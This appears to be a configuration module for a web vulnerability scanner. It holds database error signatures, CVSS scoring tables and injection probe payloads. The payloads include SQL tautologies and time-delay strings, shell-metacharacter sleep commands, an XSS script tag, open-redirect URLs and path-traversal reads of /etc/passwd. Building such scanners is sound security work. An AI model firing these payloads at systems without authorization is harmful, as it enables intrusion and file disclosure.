"""Signatures, payloads, and scoring tables shared across the scanner."""

import re

SQL_SIGNATURES = {
    "MySQL / MariaDB": [
        re.compile(r"you have an error in your sql syntax", re.IGNORECASE),
        re.compile(r"warning: mysql_", re.IGNORECASE),
        re.compile(
            r"check the manual that corresponds to your MySQL server version",
            re.IGNORECASE,
        ),
    ],
    "PostgreSQL": [
        re.compile(r"postgresql query failed", re.IGNORECASE),
        re.compile(r"pg_query\(\)", re.IGNORECASE),
        re.compile(r"ERROR:\s+syntax error at or near", re.IGNORECASE),
    ],
    "Microsoft SQL Server": [
        re.compile(r"microsoft ole db provider for sql server", re.IGNORECASE),
        re.compile(
            r"unclosed quotation mark after the character string", re.IGNORECASE
        ),
        re.compile(r"Driver.*SQL Server", re.IGNORECASE),
    ],
    "Oracle": [
        re.compile(r"ORA-\d{5}", re.IGNORECASE),
        re.compile(r"Oracle error", re.IGNORECASE),
    ],
    "SQLite": [
        re.compile(r"sqlite3\.OperationalError", re.IGNORECASE),
        re.compile(r"unrecognized token", re.IGNORECASE),
    ],
}

SQLI_PAYLOADS = ["'", '"', "' OR '1'='1", "1' AND '1'='2", '" AND "1"="2']
SQLI_SLEEP_SECONDS = 5
SQLI_TIME_PAYLOADS = [
    f" WAITFOR DELAY '0:0:{SQLI_SLEEP_SECONDS}';",
    f"'; WAITFOR DELAY '0:0:{SQLI_SLEEP_SECONDS}';",
    f" pg_sleep({SQLI_SLEEP_SECONDS});",
    f"'; select pg_sleep({SQLI_SLEEP_SECONDS});",
    f" SLEEP({SQLI_SLEEP_SECONDS});",
    f"'; SLEEP({SQLI_SLEEP_SECONDS});",
]

XSS_PAYLOAD = "d3v<script>confirm(1)</script>xss"

CMDI_SLEEP_SECONDS = 5
CMDI_PAYLOADS = [
    f"; sleep {CMDI_SLEEP_SECONDS}",
    f"| sleep {CMDI_SLEEP_SECONDS}",
    f"&& sleep {CMDI_SLEEP_SECONDS}",
    f"`sleep {CMDI_SLEEP_SECONDS}`",
    f"$(sleep {CMDI_SLEEP_SECONDS})",
]

FUZZABLE_INPUT_TYPES = {"text", "search", "password", "email", "url", "tel", "textarea"}

OPEN_REDIRECT_TARGET = "evil-external-redirect-test.example"
OPEN_REDIRECT_PAYLOADS = [
    f"https://{OPEN_REDIRECT_TARGET}",
    f"//{OPEN_REDIRECT_TARGET}",
    f"/\\/{OPEN_REDIRECT_TARGET}",
]

LFI_SIGNATURE = re.compile(r"root:.*:0:0:")
LFI_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//....//....//etc/passwd",
    "/etc/passwd",
    "../../../../../../etc/passwd%00",
]

SECURITY_HEADERS = {
    "Content-Security-Policy": "Restricts where scripts/styles/frames can load from, mitigating XSS impact.",
    "Strict-Transport-Security": "Forces browsers to use HTTPS, preventing protocol-downgrade attacks.",
    "X-Content-Type-Options": "Prevents the browser from MIME-sniffing responses away from the declared Content-Type.",
    "X-Frame-Options": "Prevents the page from being framed by other sites, mitigating clickjacking.",
    "Referrer-Policy": "Controls how much referrer information is leaked to other origins.",
}

DEFAULT_USER_AGENT = "WebScanner/2.0 (+authorized-security-testing)"

# Approximate representative CVSS v3.1 base scores per finding type. These
# describe a *typical* instance of that vulnerability class, not a
# per-target calculated score — real CVSS scoring requires knowing the
# specific impact/context of the target system, which a generic scanner
# can't determine. Treat these as a severity-ranking aid, not a certified
# CVSS assessment.
CVSS_TABLE = {
    "SQL Injection (SQLi)": (9.8, "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H"),
    "SQL Injection (Blind, time-based)": (
        9.8,
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    ),
    "OS Command Injection (Blind, time-based)": (
        9.8,
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
    ),
    "Local File Inclusion / Path Traversal": (
        7.5,
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
    ),
    "Reflected Cross-Site Scripting (XSS)": (
        6.1,
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
    ),
    "Open Redirect": (4.7, "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:N/I:L/A:N"),
    "Missing HttpOnly Cookie Flag": (
        4.3,
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N",
    ),
    "Missing Secure Cookie Flag": (4.3, "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:N/A:N"),
    "Missing Security Header: Content-Security-Policy": (
        5.3,
        "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N",
    ),
}
# Fallback if a title isn't in the table (e.g. other "Missing Security Header: *" entries)
CVSS_SEVERITY_FALLBACK = {
    "CRITICAL": (9.0, "N/A"),
    "HIGH": (7.0, "N/A"),
    "MEDIUM": (5.0, "N/A"),
    "LOW": (3.0, "N/A"),
}


def get_cvss(title, severity):
    """Looks up an approximate CVSS score/vector for a finding, falling back
    to a severity-based default if the exact title isn't in the table."""
    if title in CVSS_TABLE:
        return CVSS_TABLE[title]
    return CVSS_SEVERITY_FALLBACK.get(severity, (0.0, "N/A"))
